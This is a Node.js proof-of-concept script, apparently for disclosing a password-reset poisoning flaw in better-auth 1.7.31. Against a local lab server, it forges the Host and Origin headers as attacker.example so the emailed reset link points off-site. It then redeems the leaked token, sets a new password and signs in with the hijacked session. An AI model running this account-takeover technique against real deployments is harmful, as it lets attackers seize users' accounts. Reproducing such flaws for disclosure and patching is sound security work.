import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import http from "node:http";
import { networkInterfaces, tmpdir } from "node:os";
import { join, resolve } from "node:path";

const nodeModulesDir = process.env.BETTER_AUTH_NODE_MODULES;
const packageJsonPath = nodeModulesDir ? join(nodeModulesDir, "better-auth/package.json") : "";
if (!packageJsonPath || !existsSync(packageJsonPath)) {
  console.error("Set BETTER_AUTH_NODE_MODULES to a node_modules containing better-auth@1.7.31");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(packageJsonPath, "utf8")).version;
if (installedVersion !== "1.7.31") {
  console.error(`Expected better-auth@1.7.31, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.BETTER_AUTH_PORT ?? 33222);
const base = `http://${hostAddress}:${port}`;
const lab = mkdtempSync(join(tmpdir(), "better-auth-reset-poisoning-repro-"));
symlinkSync(resolve(nodeModulesDir), join(lab, "node_modules"), "dir");

writeFileSync(
  join(lab, "server.mjs"),
  `import http from "node:http";
import { betterAuth } from "better-auth";
import { toNodeHandler } from "better-auth/node";

const auth = betterAuth({
  secret: "0123456789abcdef0123456789abcdef",
  emailAndPassword: {
    enabled: true,
    sendResetPassword: async ({ user, url, token }) => {
      console.log("RESET_URL=" + url);
      console.log("RESET_TOKEN=" + token);
    },
  },
});
const handler = toNodeHandler(auth);
const server = http.createServer((req, res) => handler(req, res));
server.listen(Number(process.env.PORT), process.env.BIND_HOST, () => {
  console.log("READY " + process.env.PUBLIC_BASE);
});
`,
);

const child = spawn(process.execPath, [join(lab, "server.mjs")], {
  cwd: lab,
  env: {
    ...process.env,
    NODE_ENV: "production",
    PORT: String(port),
    BIND_HOST: hostAddress,
    PUBLIC_BASE: base,
  },
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
child.stdout.on("data", (chunk) => {
  serverOutput += chunk;
});
child.stderr.on("data", (chunk) => {
  serverOutput += chunk;
});

const postJson = (path, body, headers = {}) =>
  new Promise((resolveRequest, rejectRequest) => {
    const payload = JSON.stringify(body);
    const request = http.request(
      {
        host: hostAddress,
        port,
        path,
        method: "POST",
        headers: {
          "content-type": "application/json",
          "content-length": Buffer.byteLength(payload),
          ...headers,
        },
      },
      (response) => {
        let responseBody = "";
        response.on("data", (chunk) => {
          responseBody += chunk;
        });
        response.on("end", () => {
          resolveRequest({ status: response.statusCode, body: responseBody, response });
        });
      },
    );
    request.on("error", rejectRequest);
    request.end(payload);
  });

try {
  const deadline = Date.now() + 15000;
  while (Date.now() < deadline && !serverOutput.includes("READY ")) {
    if (child.exitCode !== null) break;
    await new Promise((resolveWait) => setTimeout(resolveWait, 100));
  }
  if (!serverOutput.includes("READY ")) throw new Error(`Server did not start: ${serverOutput}`);
  console.log(`better-auth=${installedVersion} listening=${base}`);

  console.log("=== 1. sign up victim ===");
  const signUp = await postJson(
    "/api/auth/sign-up/email",
    { email: "victim@example.com", password: "OriginalPass123!", name: "Victim" },
    { origin: base },
  );
  console.log(`${signUp.body}\n[HTTP ${signUp.status}]`);

  console.log("=== 2. attacker triggers password reset with poisoned Host/Origin ===");
  const resetRequest = await postJson(
    "/api/auth/request-password-reset",
    { email: "victim@example.com", redirectTo: "http://attacker.example/done" },
    { host: "attacker.example", origin: "http://attacker.example" },
  );
  console.log(`${resetRequest.body}\n[HTTP ${resetRequest.status}]`);
  await new Promise((resolveWait) => setTimeout(resolveWait, 300));

  const resetUrl = /^RESET_URL=(.+)$/m.exec(serverOutput)?.[1];
  const resetToken = /^RESET_TOKEN=(.+)$/m.exec(serverOutput)?.[1];
  console.log("=== 3. server-generated email link points at attacker host ===");
  console.log(`RESET_URL=${resetUrl}`);
  console.log(`RESET_TOKEN=${resetToken}`);
  if (!resetUrl?.startsWith("http://attacker.example/") || !resetToken) {
    throw new Error(`Expected attacker reset link, got ${resetUrl}`);
  }

  console.log("=== 4. attacker redeems token on victim origin ===");
  const reset = await postJson(
    "/api/auth/reset-password",
    { newPassword: "AttackerPass123!", token: resetToken },
    { origin: base },
  );
  console.log(`${reset.body}\n[HTTP ${reset.status}]`);

  console.log("=== 5. attacker signs in as victim ===");
  const signIn = await postJson(
    "/api/auth/sign-in/email",
    { email: "victim@example.com", password: "AttackerPass123!" },
    { origin: base },
  );
  console.log(`${signIn.body}\n[HTTP ${signIn.status}]`);
  const cookie = (signIn.response.headers["set-cookie"] ?? [])
    .map((entry) => entry.split(";")[0])
    .join("; ");
  if (!cookie) throw new Error(`No session cookie: ${signIn.body}`);

  console.log("=== 6. taken-over session ===");
  const session = await new Promise((resolveRequest, rejectRequest) => {
    const request = http.request(
      {
        host: hostAddress,
        port,
        path: "/api/auth/get-session",
        method: "GET",
        headers: { host: `${hostAddress}:${port}`, cookie },
      },
      (response) => {
        let responseBody = "";
        response.on("data", (chunk) => {
          responseBody += chunk;
        });
        response.on("end", () => {
          resolveRequest({ status: response.statusCode, body: responseBody });
        });
      },
    );
    request.on("error", rejectRequest);
    request.end();
  });
  console.log(`${session.body}\n[HTTP ${session.status}]`);
} finally {
  child.kill("SIGTERM");
  await new Promise((resolveExit) => {
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      resolveExit();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolveExit();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
